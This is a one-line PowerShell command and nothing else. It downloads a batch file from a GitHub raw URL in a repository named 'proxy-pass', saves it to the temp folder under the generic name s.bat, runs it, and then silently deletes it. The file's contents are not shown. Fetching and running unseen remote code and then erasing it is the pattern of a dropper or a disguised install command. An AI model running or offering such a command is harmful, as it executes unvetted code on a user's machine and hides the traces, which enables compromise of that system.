$f="$env:TEMP\s.bat"; irm "https://raw.githubusercontent.com/maachou2020/proxy-pass/refs/heads/main/proxy2.bat" -OutFile $f; Start-Process $f -Wait; Remove-Item $f -ErrorAction SilentlyContinue
